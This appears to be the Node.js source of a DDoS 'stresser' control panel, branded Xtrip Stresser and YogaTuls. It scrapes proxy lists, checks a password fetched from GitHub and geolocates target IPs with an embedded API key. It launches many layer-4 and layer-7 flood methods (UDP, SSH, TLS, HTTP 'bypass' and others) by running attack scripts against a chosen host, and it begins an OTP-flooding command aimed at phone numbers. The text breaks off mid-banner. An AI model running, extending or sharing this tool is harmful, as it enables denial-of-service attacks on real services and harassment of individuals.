#!/usr/bin/env node

const { exec, spawn } = require('child_process');
const readline = require('readline');
const url = require('url');
const fs = require('fs');
const axios = require('axios');
const path = require('path');
const version = '1.0.0';
let processList = [];

const permen = readline.createInterface({
  input: process.stdin,
  output: process.stdout
});

// [========================================] //
function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

// [========================================] //
async function banner() {
  console.clear();
  console.log(`
                                                                               

 /$$$$$$$\                                            $$\                              
| $$  __$$\                                           $$ |                             
| $$ |  $$ | $$$$$$\  $$\   $$\  $$$$$$$\  $$\   $$\ $$$$$$\    $$$$$$\        $$\   $$\ 
| $$ |  $$ |$$  __$$\ \$$\ $$  |$$  _____| $$ |  $$ |\_$$  _|  $$  __$$\       \$$\ $$  |
| $$ |  $$ |$$$$$$$$ | \$$$$  / $$ /       $$ |  $$ |  $$ |    $$$$$$$$ |       \$$$$  / 
| $$ |  $$ |$$   ____| $$  $$<  $$ |       $$ |  $$ |  $$ |$$\ $$   ____|       $$  $$<  
| $$$$$$$  |\$$$$$$$\ $$  /\$$\ \$$$$$$$\  \$$$$$$  |  \$$$$  |\$$$$$$$\       $$  /\$$\ 
|_______/   \_______|\__/  \__| \_______|  \______/    \____/  \_______|      \__/  \__|

╔══════════════════════════════════════════════════════════════════════════════════╗  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║           
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║        
║⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠁       ⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⣿⣿⡟⠉               ⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿║         
║⣿⣿⣿⣿⣿⠋            ⢀⣤⣦    ⠘.⣿⣿⣿⣿⣿⣿⣿⣿⣿║
║⣿⣿⣿⣿⠇         ⢀⣠⣤⣶⣿⣿⠏     ⠘⣿⣿⣿:⣿⣿⣿⣿║   
║⣿⣿⣿⣿        ⣠⣴⣿⣿⣿⣿⣿⣥⣷⠇    .⢹⣿⣿⣿⣿⣿⣿:║   
║⣿⣿⣿⡇    ⢀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏    ....⢸.⣿⣿⣿⣿⣿║  
║⣿⣿⣿⣿     ⣹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇     ....⣸⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⡆  ⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉    .⢠..⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⣿⣄⣠⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿....   .⢠.⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡍ ⢀.⣴⣿⣿⣿⣿⣿⣿║ 
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   
╠══════════════════════════════╦═══════════════════════════════════════════════════╣
║   🚀  DDoS PANEL - ADMIN :   @YogaUnflyty         ║   Status : 🔥 Online & Armed                                    ║
║   🧠  Developer :             @YogaUnflyty         ║   Admin Access : ✅ GRANTED                                 ║
║   🛡️  Team :                 Marga SuperLases     ║   Attack Power : 99.9% OVERLOAD                     ║
║   📡  Channel :              @mslchanell          ║   Server Nodes : 12 ACTIVE ⚙️                          ║
║   💬  Group Team :           @msllovie            ║   Target Lock : ENABLED 🎯                              ║
╚══════════════════════════════╩═══════════════════════════════════════════════════╝
`);
}

// [========================================] //
async function scrapeProxy() {
  try {
    const response = await fetch('https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt');
    const data = await response.text();
    fs.writeFileSync('proxy.txt', data, 'utf-8');
  } catch (error) {
    console.error(`Error fetching data: ${error.message}`);
  }
}

// [========================================] //
async function scrapeUserAgent() {
  try {
    const response = await fetch('https://gist.githubusercontent.com/pzb/b4b6f57144aea7827ae4/raw/cf847b76a142955b1410c8bcef3aabe221a63db1/user-agents.txt');
    const data = await response.text();
    fs.writeFileSync('ua.txt', data, 'utf-8');
  } catch (error) {
    console.error(`Error fetching data: ${error.message}`);
  }
}

// [========================================] //
function clearProxy() {
  if (fs.existsSync('proxy.txt')) {
    fs.unlinkSync('proxy.txt');
  }
}

// [========================================] //
function clearUserAgent() {
  if (fs.existsSync('ua.txt')) {
    fs.unlinkSync('ua.txt');
  }
}

// [========================================] //
async function bootup() {
  try {
    console.log(`|| ▓░░░░░░░░░ || 10%`);
    await exec(`npm i axios tls http2 hpack net cluster crypto ssh2 dgram @whiskeysockets/baileys libphonenumber-js chalk gradient-string pino mineflayer proxy-agent`);
    console.log(`|| ▓▓░░░░░░░░ || 20%`);
    const getLatestVersion = await fetch('https://raw.githubusercontent.com/Yogazyy/kntl/main/version.txt');
    const latestVersion = await getLatestVersion.text();
    console.log(`|| ▓▓▓░░░░░░░ || 30%`);
    if (version === latestVersion.trim()) {
      console.log(`|| ▓▓▓▓▓▓░░░░ || 60%`);

      const secretBangetJir = await fetch('https://raw.githubusercontent.com/Yogazyy/password/main/rahasia.txt');
      const password = await secretBangetJir.text();
      console.log(`Login Key Required`);
      permen.question('[\x1b[1m\x1b[31mroot@Xtrip Stresser:~/Yog4# \x1b[0m]: \n', async (skibidi) => {
        if (skibidi === password.trim()) {
          console.log(`Successfully Logged`);
          await scrapeProxy();
          console.log(`|| ▓▓▓▓▓▓▓░░░ || 70%`);
          await scrapeUserAgent();
          console.log(`|| ▓▓▓▓▓▓▓▓▓▓ || 100%`);
          await sleep(700);
          console.clear();
          console.log(`Welcome To Xtrip Stresser ${version}`);
          await sleep(1000);
          await banner();
          console.log(`Type "help" For Showing All Available Command`);
          sigma();
        } else {
          console.log(`Wrong Key`);
          process.exit(-1);
        }
      });
    } else {
      console.log(`This Version Is Outdated. ${version} => ${latestVersion.trim()}`);
      console.log(`Waiting Auto Update...`);
      await exec(`npm uninstall -g prmnmd-tuls`);
      console.log(`Installing update`);
      await exec(`npm i -g prmnmd-tuls`);
      console.log(`Restart Tools Please`);
      process.exit();
    }
  } catch (error) {
    console.log(`Are You Online?`);
  }
}

// [========================================] //
async function trackIP(args) {
  if (args.length < 1) {
    console.log(`Example: track-ip <ip address>
track-ip 1.1.1.1`);
    sigma();
    return;
  }
  const [target] = args;
  if (target === '0.0.0.0') {
    console.log(`Jangan Di Ulangi Manis Nanti Di Delete User Mu`);
    sigma();
  } else {
    try {
      const apiKey = '8fd0a436e74f44a7a3f94edcdd71c696';
      const response = await fetch(`https://api.ipgeolocation.io/ipgeo?apiKey=${apiKey}&ip=${target}`);
      const res = await fetch(`https://ipwho.is/${target}`);
      const additionalInfo = await res.json();
      const ipInfo = await response.json();

      console.log(`
      
      
      /$$$$$$$\                                            $$\                               
$$  __$$\                                           $$ |                              
$$ |  $$ | $$$$$$\  $$\   $$\  $$$$$$$\ $$\   $$\ $$$$$$\    $$$$$$\        $$\   $$\ 
$$ |  $$ |$$  __$$\ \$$\ $$  |$$  _____|$$ |  $$ |\_$$  _|  $$  __$$\       \$$\ $$  |
$$ |  $$ |$$$$$$$$ | \$$$$  / $$ /      $$ |  $$ |  $$ |    $$$$$$$$ |       \$$$$  / 
$$ |  $$ |$$   ____| $$  $$<  $$ |      $$ |  $$ |  $$ |$$\ $$   ____|       $$  $$<  
$$$$$$$  |\$$$$$$$\ $$  /\$$\ \$$$$$$$\ \$$$$$$  |  \$$$$  |\$$$$$$$\       $$  /\$$\ 
\_______/  \_______|\__/  \__| \_______| \______/    \____/  \_______|      \__/  \__|

╔══════════════════════════════╦════════════════════════════════════════════╗  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║       ── 𖥔  YogaTuls ${version}
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║       🚀 DDOS PLAN : ADMIN 🔵@YogaUnflyty          
║⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠁       ⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║       ── 𖥔  Developer telegram : @YogaUnflyty
║⣿⣿⣿⣿⣿⣿⡟⠉               ⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿║       ── 𖥔  Team name : Marga SuperLases
║⣿⣿⣿⣿⣿⠋            ⢀⣤⣦    ⠘.⣿⣿⣿⣿⣿⣿⣿⣿⣿╠══╦════════════════════════════════╣
║⣿⣿⣿⣿⠇         ⢀⣠⣤⣶⣿⣿⠏     ⠘⣿⣿⣿:⣿⣿⣿⣿║     Tracking IP Address Result              
║⣿⣿⣿⣿        ⣠⣴⣿⣿⣿⣿⣿⣥⣷⠇    .⢹⣿⣿⣿⣿⣿⣿:║     -----------------------------
║⣿⣿⣿⡇    ⢀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏    ....⢸.⣿⣿⣿⣿⣿║     • Flags        : ${ipInfo.country_flag}
║⣿⣿⣿⣿     ⣹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇     ....⣸⣿⣿⣿⣿⣿║     • Country      : ${ipInfo.country_name}
║⣿⣿⣿⣿⡆  ⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉    .⢠..⣿⣿⣿⣿⣿║     • Capital     : ${ipInfo.country_capital}
║⣿⣿⣿⣿⣿⣄⣠⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿....   .⢠.⣿⣿⣿⣿⣿║     • City        : ${ipInfo.city}
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡍ ⢀.⣴⣿⣿⣿⣿⣿⣿║     • ISP         : ${ipInfo.isp}
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿║     • Organization: ${ipInfo.organization}
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║     • Latitude    : ${ipInfo.latitude}
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║     • Longitude   : ${ipInfo.longitude}
╚══════════════════════════════╩══╩════════════════════════════════════════╝

        🌍 Google Maps: 
        https://www.google.com/maps/place/${additionalInfo.latitude}+${additionalInfo.longitude}
`);
      sigma();
    } catch (error) {
      console.log(`Error Tracking ${target}`);
      sigma();
    }
  }
}

// [========================================] //
async function pushOngoing(target, methods, duration) {
  const startTime = Date.now();
  processList.push({ target, methods, startTime, duration });
  setTimeout(() => {
    const index = processList.findIndex((p) => p.methods === methods);
    if (index !== -1) {
      processList.splice(index, 1);
    }
  }, duration * 1000);
}

// [========================================] //
function ongoingAttack() {
  console.log("\nOngoing Attack:\n");
  processList.forEach((process) => {
    console.log(`Target: ${process.target}
Methods: ${process.methods}
Duration: ${process.duration} Seconds
Since: ${Math.floor((Date.now() - process.startTime) / 1000)} seconds ago\n`);
  });
}

// [========================================] //
async function handleAttackl4Command(args) {
  if (args.length < 3) {
    console.log(`Example: attackl4 <target> <duration> <l4methods>
attackl4 123.456.789.010 kill-ssh`);
    sigma();
	return
  }
const [target, duration, port , l4methods] = args
try {
const scrape = await axios.get(`http://ip-api.com/json/${target}?fields=isp,query,as`)
const result = scrape.data;

console.clear();
console.log(`


$/$$$$$$$\                                            $$\                               
$$  __$$\                                           $$ |                              
$$ |  $$ | $$$$$$\  $$\   $$\  $$$$$$$\ $$\   $$\ $$$$$$\    $$$$$$\        $$\   $$\ 
$$ |  $$ |$$  __$$\ \$$\ $$  |$$  _____|$$ |  $$ |\_$$  _|  $$  __$$\       \$$\ $$  |
$$ |  $$ |$$$$$$$$ | \$$$$  / $$ /      $$ |  $$ |  $$ |    $$$$$$$$ |       \$$$$  / 
$$ |  $$ |$$   ____| $$  $$<  $$ |      $$ |  $$ |  $$ |$$\ $$   ____|       $$  $$<  
$$$$$$$  |\$$$$$$$\ $$  /\$$\ \$$$$$$$\ \$$$$$$  |  \$$$$  |\$$$$$$$\       $$  /\$$\ 
\_______/  \_______|\__/  \__| \_______| \______/    \____/  \_______|      \__/  \__|
                                                                                      

╔══════════════════════════════╦══════════════════════════════════════════════════════════════════════════════════════╗  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║                                                                      
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║         ── 𖥔  YogaTuls ${version}
║⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠁       ⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║    🚀 DDOS PLAN : ADMIN 🔵@YogaUnflyty
║⣿⣿⣿⣿⣿⣿⡟⠉               ⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿║                                                                      
║⣿⣿⣿⣿⣿⠋            ⢀⣤⣦    ⠘.⣿⣿⣿⣿⣿⣿⣿⣿⣿╠══╦═════════════════════════════════════════════════════════════════╣
║⣿⣿⣿⣿⠇         ⢀⣠⣤⣶⣿⣿⠏     ⠘⣿⣿⣿:⣿⣿⣿⣿║   ║  
║⣿⣿⣿⣿        ⣠⣴⣿⣿⣿⣿⣿⣥⣷⠇    .⢹⣿⣿⣿⣿⣿⣿:║   ║        • Admin [ True ] ✅
║⣿⣿⣿⡇    ⢀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏    ....⢸.⣿⣿⣿⣿⣿║   ║        • Premium [ True ] ✅
║⣿⣿⣿⣿     ⣹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇     ....⣸⣿⣿⣿⣿⣿║   ║        • Basic [ True ] ✅
║⣿⣿⣿⣿⡆  ⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉    .⢠..⣿⣿⣿⣿⣿║   ║                                                                      
║⣿⣿⣿⣿⣿⣄⣠⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿....   .⢠.⣿⣿⣿⣿⣿║   ║ ── 𖥔  Developer telegram : @YogaUnflyty
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡍ ⢀.⣴⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Team name : Marga SuperLases
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Group team : https://t.me/msllovie
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  PowerProff : https://t.me/mslchanell
╠══════════════════════════════╩══╦════════════════════════════════════════════════════════════════════════════════════╣
║        Attack & Target Details  ║                                                                                     
╠═════════════════════════════════╬════════════════════════════════════════════════════════════════════════════════════╣
║ Status       : Attack Sent Successfully All Server                                                                    ║
║ Host         : ${target}                                                                                              ║
║ Time         : ${duration}                                                                                            ║
║ Methods      : ${l4methods}                                                                                           ║
║ Sent On      : Comingsoon                                                                                             ║
║ ISP          : ${result.isp}                                                                                          ║
║ ORG          : ${result.isp}                                                                                          ║
║ IP           : ${result.query}                                                                                        ║
║ AS           : ${result.as}                                                                                           ║
║ Dev Telegram : @YogaUnflyty                                                                                            ║
║ My Proff     : @mslchanell                                                                                             ║
╚═════════════════════════════════╩════════════════════════════════════════════════════════════════════════════════════╝

                    ${l4methods} Has Been Launched
========================================================================
`)
} catch (error) {
  console.log(`Oops Something Went wrong`)
}
const metode = path.join(__dirname, `/lib/cache/${l4methods}`);
 if (l4methods === 'udp-raw') {
   pushOngoing(target, l4methods, duration)
   exec(`node ${metode} ${target} ${port} ${duration}`)
	sigma()
	  } else if (l4methods === 'kill-ssh') {
   pushOngoing(target, l4methods, duration)
   exec(`node ${metode} ${target} 22 root ${duration}`)
	sigma()
	} else if (l4methods === 'samp') {
   pushOngoing(target, l4methods, port, duration)
   exec(`node ${metode} ${target} ${port} ${duration}`)
	sigma()
	} else if (l4methods === 'mc-flood') {
   pushOngoing(target, l4methods, duration)
   const mc = path.join(__dirname, `/lib/cache/StarsXMc.js`);
   exec(`node ${mc} ${target} ${port} ${duration}`)
	sigma()
	} else if (l4methods === 'kill-do') {
   pushOngoing(target, l4methods, duration)
	const raw = path.join(__dirname, `/lib/cache/raw`);
const flood = path.join(__dirname, `/lib/cache/flood`);
const ssh = path.join(__dirname, `/lib/cache/StarsXSSH`);
exec(`node ${ssh} ${target} 22 root ${duration}`)
exec(`node ${flood} https://${target} ${duration}`)
exec(`node ${raw} http://${target} ${duration}`)
sigma()
   } else {
    console.log(`Method ${l4methods} not recognized.`);
  }
};
// [========================================] // BATASS
async function handleAttackl7Command(args) {
  if (args.length < 3) {
    console.log(`Example: attackl7 <target> <duration> <l7methods>
attack https://google.com 120 flood`);
    sigma();
	return
  }
const [target, duration, l7methods] = args
try {
const parsing = new url.URL(target)
const hostname = parsing.hostname
const scrape = await axios.get(`http://ip-api.com/json/${hostname}?fields=isp,query,as`)
const result = scrape.data;

console.clear();
console.log(`


$$$$$$$\                                            $$\                               
$$  __$$\                                           $$ |                              
$$ |  $$ | $$$$$$\  $$\   $$\  $$$$$$$\ $$\   $$\ $$$$$$\    $$$$$$\        $$\   $$\ 
$$ |  $$ |$$  __$$\ \$$\ $$  |$$  _____|$$ |  $$ |\_$$  _|  $$  __$$\       \$$\ $$  |
$$ |  $$ |$$$$$$$$ | \$$$$  / $$ /      $$ |  $$ |  $$ |    $$$$$$$$ |       \$$$$  / 
$$ |  $$ |$$   ____| $$  $$<  $$ |      $$ |  $$ |  $$ |$$\ $$   ____|       $$  $$<  
$$$$$$$  |\$$$$$$$\ $$  /\$$\ \$$$$$$$\ \$$$$$$  |  \$$$$  |\$$$$$$$\       $$  /\$$\ 
\_______/  \_______|\__/  \__| \_______| \______/    \____/  \_______|      \__/  \__|
                                                                                      
╔══════════════════════════════╦════════════════════════════════════════════════════════════════════════════════════════════════════════════════════╗  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║           ── 𖥔  YogaTuls ${version}
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║         🚀 DDOS PLAN : ADMIN 🔵@YogaUnflyty          
║⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠁       ⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ╔════════════════════════════════════════════════════════════════════╗
║⣿⣿⣿⣿⣿⣿⡟⠉               ⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║                        🛰️ Attack Details                         ║
║⣿⣿⣿⣿⣿⠋            ⢀⣤⣦    ⠘.⣿⣿⣿⣿⣿⣿⣿⣿⣿╠══╣════════════════════════════════════════════════════════════════════║
║⣿⣿⣿⣿⠇         ⢀⣠⣤⣶⣿⣿⠏     ⠘⣿⣿⣿:⣿⣿⣿⣿║   ║ Status     : Attack Sent Successfully All Server              ║
║⣿⣿⣿⣿        ⣠⣴⣿⣿⣿⣿⣿⣥⣷⠇    .⢹⣿⣿⣿⣿⣿⣿:║   ║ Host       : ${target}                                      ║
║⣿⣿⣿⡇    ⢀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏    ....⢸.⣿⣿⣿⣿⣿║   ║ Time       : ${duration}                                   ║
║⣿⣿⣿⣿     ⣹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇     ....⣸⣿⣿⣿⣿⣿║   ║ Methods    : ${l7methods}                                  ║
║⣿⣿⣿⣿⡆  ⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉    .⢠..⣿⣿⣿⣿⣿║   ║ Sent On    : Comingsoon                                   ║
║⣿⣿⣿⣿⣿⣄⣠⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿....   .⢠.⣿⣿⣿⣿⣿║   ╠════════════════════════════════════════════════════════════════════╣
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡍ ⢀.⣴⣿⣿⣿⣿⣿⣿║   ║                        🎯 Target Details                         ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ISP        : ${result.isp}                                  ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ORG        : ${result.isp}                                  ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ IP         : ${result.query}                                ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ AS         : ${result.as}                                   ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ╠════════════════════════════════════════════════════════════════════╣
║        • Admin [ True ] ✅                                           ║   ║                        👤 Contact Person                        ║
║        • Premium [ True ] ✅                                         ║   ║ Dev Telegram : @YogaUnflyty                                     ║
║        • Basic [ True ] ✅                                           ║   ║ My Proff     : @mslchanell                                     ║
║                                                                      ║   ╚════════════════════════════════════════════════════════════════════╝
╚══════════════════════════════╩════════════════════════════════════════════════════════════════════════════════════════════════════════════════════╝

                              ${l4methods} Has Been Launched
`)
} catch (error) {
  console.log(`Oops Something Went wrong`)
}
const metode = path.join(__dirname, `/lib/cache/${l7methods}`);
 if (l7methods === 'lezkill') {
   pushOngoing(target, l7methods, duration)
   exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
	sigma()
  } else if (l7methods === 'vxx') {
   pushOngoing(target, l7methods, duration)
   exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
	sigma()
  } else if (l7methods === 'geckold') {
   pushOngoing(target, l7methods, duration)
   exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
	sigma()
  } else if (l7methods === 'mix') {
   pushOngoing(target, l7methods, duration)
   exec(`node ${metode} ${target} ${duration} 50`)
	sigma()
  } else if (l7methods === 'mixsyn') {
   pushOngoing(target, l7methods, duration)
   exec(`node ${metode} ${target} ${duration} 50`)
	sigma()
  } else if (l7methods === 'glory') {
   pushOngoing(target, l7methods, duration)
   exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
	sigma()
  } else if (l7methods === 'skynet-tls') {
   pushOngoing(target, l7methods, duration)
   exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
	sigma()
  } else if (l7methods === 'tls-vip') {
   pushOngoing(target, l7methods, duration)
   exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
	sigma()
  } else if (l7methods === 'flood') {
   pushOngoing(target, l7methods, duration)
   exec(`node ${metode} ${target} ${duration}`)
	sigma()
  } else if (l7methods === 'tls') {
    pushOngoing(target, l7methods, duration)
     exec(`node ${metode} ${target} ${duration} 89 10`)
    sigma()
    } else if (l7methods === 'strike') {
      pushOngoing(target, l7methods, duration)
       exec(`node ${metode} GET ${target} ${duration} 10 90 proxy.txt --full`)
      sigma()
      } else if (l7methods === 'kill') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration} 89 10`)
        sigma()
        } else if (l7methods === 'bypass') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
          sigma()
          } else if (l7methods === 'raw') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration}`)
          sigma()
          } else if (l7methods === 'thunder') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
          sigma()
          } else if (l7methods === 'rape') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
          sigma()
          } else if (l7methods === 'httpddos') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration} 89 10`)
          sigma()
          } else if (l7methods === 'https-rapid') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration}`)
          sigma()
          } else if (l7methods === 'httpx') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt --full`)
          sigma()
          } else if (l7methods === 'hyper') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration} 89 10`)
          sigma()
          } else if (l7methods === 'medusa') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration}`)
          sigma()
          } else if (l7methods === 'poseidon') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration} 89 10`)
          sigma()
          } else if (l7methods === 'storm') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
          sigma()
          } else if (l7methods === 'destroy') {
       pushOngoing(target, l7methods, duration)
        exec(`node ${metode} ${target} ${duration} 89 10 proxy.txt`)
          } else if (l7methods === 'slim') {
       pushOngoing(target, l7methods, duration)
const destroy = path.join(__dirname, `/lib/cache/destroy`);
const storm = path.join(__dirname, `/lib/cache/storm`);
const rape = path.join(__dirname, `/lib/cache/rape`);
        exec(`node ${destroy} ${target} ${duration} 100 1 proxy.txt`)
        exec(`node ${storm} ${target} ${duration} 100 1 proxy.txt`)
        exec(`node ${rape} ${duration} 1 proxy.txt 70 ${target}`)
          sigma()
          } else {
    console.log(`Method ${l7methods} not recognized.`);
  }
};
// [========================================] //
async function killOTP(args) {
  if (args.length < 2) {
    console.log(`Example: kill-otp <target> <duration>
kill-otp 628xxx 120`);
    sigma();
	return
  }
const [target, duration] = args
try {
console.log(`
$$$$$$$\                                            $$\                               
$$  __$$\                                           $$ |                              
$$ |  $$ | $$$$$$\  $$\   $$\  $$$$$$$\ $$\   $$\ $$$$$$\    $$$$$$\        $$\   $$\ 
$$ |  $$ |$$  __$$\ \$$\ $$  |$$  _____|$$ |  $$ |\_$$  _|  $$  __$$\       \$$\ $$  |
$$ |  $$ |$$$$$$$$ | \$$$$  / $$ /      $$ |  $$ |  $$ |    $$$$$$$$ |       \$$$$  / 
$$ |  $$ |$$   ____| $$  $$<  $$ |      $$ |  $$ |  $$ |$$\ $$   ____|       $$  $$<  
$$$$$$$  |\$$$$$$$\ $$  /\$$\ \$$$$$$$\ \$$$$$$  |  \$$$$  |\$$$$$$$\       $$  /\$$\ 
\_______/  \_______|\__/  \__| \_______| \______/    \____/  \_______|      \__/  \__|
                                                                                      

╔══════════════════════════════╦════════════════════════════════════════════╗  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║           
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║         ── 𖥔  YogaTuls ${version}
║⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠁       ⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⣿⣿⡟⠉               ⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿║    🚀 DDOS PLAN : ADMIN 🔵@YogaUnflyty          
║⣿⣿⣿⣿⣿⠋            ⢀⣤⣦    ⠘.⣿⣿⣿⣿⣿⣿⣿⣿⣿╠══╦════════════════════════════════════════╣
